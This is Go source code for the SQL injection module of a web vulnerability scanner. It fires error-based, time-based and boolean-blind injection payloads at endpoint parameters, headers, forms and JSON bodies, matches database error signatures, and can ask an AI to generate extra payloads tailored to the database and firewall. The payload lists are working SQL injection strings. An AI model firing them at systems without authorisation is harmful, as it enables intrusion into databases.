package webvuln

import (
	"context"
	"io"
	"net/url"
	"strings"
	"sync"
	"time"

	"the_almighty/internal/ai"
	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

type sqliScanner struct{}

func NewSQLiScanner() Scanner       { return &sqliScanner{} }
func (s *sqliScanner) Name() string { return "sqli" }

// ── Payloads ──────────────────────────────────────────────────────────────────

// errorPayloads trigger database error messages (non-destructive detection only).
var sqliErrorPayloads = []string{
	"'", `"`, "`", `\`, `'--`, `"--`,
	"1' OR '1'='1", `1" OR "1"="1`, "1' OR 1=1--", "1 OR 1=1",
	"' OR 'x'='x", "') OR ('x'='x",
	"1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--", "1' UNION SELECT NULL,NULL,NULL--",
	"' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--",
	"' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
	"' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(0x7e,(SELECT version()),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
}

// sqliTimeCore is a curated one-per-engine subset used for the multi-surface
// time-based pass (keeps form/json fuzzing cost bounded).
var sqliTimeCore = []struct {
	payload string
	delay   time.Duration
}{
	{"' OR SLEEP(5)-- -", 5 * time.Second},            // MySQL
	{"' OR pg_sleep(5)-- -", 5 * time.Second},         // PostgreSQL
	{"'; WAITFOR DELAY '0:0:5'-- -", 5 * time.Second}, // MSSQL
	{"1 AND SLEEP(5)", 5 * time.Second},               // numeric MySQL
}

// boolPayloads come in TRUE/FALSE pairs — detects blind boolean SQLi via diff.
var sqliBoolPairs = []struct{ truePayload, falsePayload string }{
	{"1' AND '1'='1", "1' AND '1'='2"},
	{"1 AND 1=1", "1 AND 1=2"},
	{"1' AND 1=1--", "1' AND 1=2--"},
	{"' OR 1=1--", "' OR 1=2--"},
}

// errorSignatures are database error substrings that indicate SQLi.
var sqliErrorSignatures = []string{
	// MySQL
	"you have an error in your sql syntax",
	"warning: mysql",
	"mysql_fetch_array",
	"mysql_num_rows",
	"supplied argument is not a valid mysql",
	"unclosed quotation mark after the character string",
	// MSSQL
	"microsoft ole db provider for sql server",
	"odbc sql server driver",
	"sql server",
	"ora-01756", "ora-00933", "ora-00907",
	"microsoft jet database engine",
	"unclosed quotation mark",
	// PostgreSQL
	"postgresql query failed",
	"pg_query()",
	"pg_exec()",
	"supplied argument is not a valid postgresql",
	"warning: pg_",
	// SQLite
	"sqlite3::sqliteexception",
	"sqlite exception",
	"sqliteexception",
	// Oracle
	"quoted string not properly terminated",
	"oracle odbc",
	"ora-00936",
	// Generic
	"syntax error in query expression",
	"data type mismatch in criteria expression",
	"unexpected end of command in statement",
	"division by zero",
}

// ── Scanner ───────────────────────────────────────────────────────────────────

func (s *sqliScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 10)

	report := func(f types.Finding) {
		mu.Lock()
		findings = append(findings, f)
		mu.Unlock()
	}

	// ── Error-based across ALL injection surfaces (query/path/header/form/json) ──
	scanInjectable(ctx, endpoints, func(ctx context.Context, endpoint string, pt injPoint) {
		payloads := mergePayloads(sqliErrorPayloads, nil)
		srcOf := func(i int) string {
			if i < len(sqliErrorPayloads) {
				return "builtin"
			}
			return "ai"
		}
		// AI-assisted: append DB-tailored error payloads. Confirmed by the same
		// SQL-error-signature oracle below, so hallucinations just fail and drop.
		if ai.PayloadAvailable() {
			if base, err := sendInjected(ctx, endpoint, pt, "1"); err == nil && base != nil {
				tech, waf, _ := respTech(base)
				if t := scanStateTech(ctx); len(t) > 0 {
					tech = append(tech, t...)
				}
				if w := scanStateWAF(ctx); w != "" && waf == "" {
					waf = w
				}
				aiPs := aiPayloads(ctx, ai.PayloadContext{
					VulnClass:  "sqli",
					Surface:    pt.Surface,
					Param:      pt.Name,
					URL:        endpoint,
					Reflection: "error-based SQL injection; goal is to provoke a verbose database error",
					Tech:       tech,
					WAF:        waf,
					Extra:      semanticExtra(pt.Name),
				}, 12)
				payloads = mergePayloads(sqliErrorPayloads, aiPs)
			}
		}
		payloads = encodedPayloadVariants(ctx, payloads)
		for i, payload := range payloads {
			resp, err := sendInjected(ctx, endpoint, pt, payload)
			if err != nil || resp == nil {
				continue
			}
			if hit, sig := sqliErrorInResp(resp); hit {
				report(types.Finding{
					Type:  "sqli",
					Value: endpoint,
					Meta: map[string]any{
						"parameter":      pt.Name,
						"surface":        pt.Surface,
						"payload":        payload,
						"payload_source": srcOf(i),
						"type":           "error-based",
						"signature":      sig,
					},
				})
				logger.Info("webvuln: SQLi(error, %s) at %s %s=%s", srcOf(i), endpoint, pt.Surface, pt.Name)
				return
			}
		}
	})

	// ── Time-based blind across query/form/json surfaces (double-confirmed) ──
	scanInjectable(ctx, endpoints, func(ctx context.Context, endpoint string, pt injPoint) {
		if !timeSurface(pt.Surface) {
			return
		}
		for _, tp := range sqliTimeCore {
			if timeConfirmedInject(ctx, endpoint, pt, "1", tp.payload, tp.delay) {
				report(types.Finding{
					Type:  "sqli",
					Value: endpoint,
					Meta: map[string]any{
						"parameter": pt.Name,
						"surface":   pt.Surface,
						"payload":   tp.payload,
						"type":      "time-based-blind",
						"delay_ms":  tp.delay.Milliseconds(),
					},
				})
				logger.Info("webvuln: SQLi(time-blind) found at %s %s=%s", endpoint, pt.Surface, pt.Name)
				return
			}
		}
	})

	// ── Boolean-based blind — query params only (needs diff control) ──
	for _, ep := range endpoints {
		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()

			u, err := url.Parse(endpoint)
			if err != nil || len(u.Query()) == 0 {
				return
			}

			for param := range u.Query() {
				for _, bp := range sqliBoolPairs {
					trueURL := buildFuzzedURL(u, param, bp.truePayload)
					falseURL := buildFuzzedURL(u, param, bp.falsePayload)
					if checkSQLiBool(ctx, trueURL, falseURL) {
						report(types.Finding{
							Type:  "sqli",
							Value: trueURL,
							Meta: map[string]any{
								"parameter":     param,
								"true_payload":  bp.truePayload,
								"false_payload": bp.falsePayload,
								"type":          "boolean-based-blind",
							},
						})
						logger.Info("webvuln: SQLi(bool-blind) found at %s param=%s", endpoint, param)
						goto nextParam
					}
				}
			nextParam:
			}
		}(ep)
	}

	wg.Wait()
	return findings
}

// ── Detectors ─────────────────────────────────────────────────────────────────

// sqliErrorInResp reports whether a response body carries a known SQL error
// signature. Signature-only (no bare-500 heuristic) to keep false positives low
// across all injection surfaces.
func sqliErrorInResp(resp *httpengine.Response) (bool, string) {
	bodyLower := strings.ToLower(string(resp.Body))
	for _, sig := range sqliErrorSignatures {
		if strings.Contains(bodyLower, sig) {
			return true, sig
		}
	}
	return false, ""
}

// checkSQLiBool compares body lengths for true vs. false payloads.
// A significant difference (>5%) indicates boolean-based blind SQLi.
func checkSQLiBool(ctx context.Context, trueURL, falseURL string) bool {
	tCtx, cancel := context.WithTimeout(ctx, 8*time.Second)
	defer cancel()

	trueResp, err := httpengine.Get(tCtx, httpengine.Default, trueURL, nil)
	if err != nil {
		return false
	}
	trueBody, err := io.ReadAll(io.LimitReader(trueResp.Body, 256*1024))
	trueResp.Body.Close()
	if err != nil {
		return false
	}

	fCtx, cancel2 := context.WithTimeout(ctx, 8*time.Second)
	defer cancel2()
	falseResp, err := httpengine.Get(fCtx, httpengine.Default, falseURL, nil)
	if err != nil {
		return false
	}
	falseBody, err := io.ReadAll(io.LimitReader(falseResp.Body, 256*1024))
	falseResp.Body.Close()
	if err != nil {
		return false
	}

	tLen, fLen := len(trueBody), len(falseBody)
	if tLen == 0 || fLen == 0 {
		return false
	}
	// Both responses must be non-empty and status codes should differ
	if trueResp.StatusCode != falseResp.StatusCode {
		return true
	}
	// Length difference > 10% of the larger response = boolean difference detected
	diff := abs(tLen - fLen)
	larger := max(tLen, fLen)
	return float64(diff)/float64(larger) > 0.10
}

func abs(x int) int {
	if x < 0 {
		return -x
	}
	return x
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}
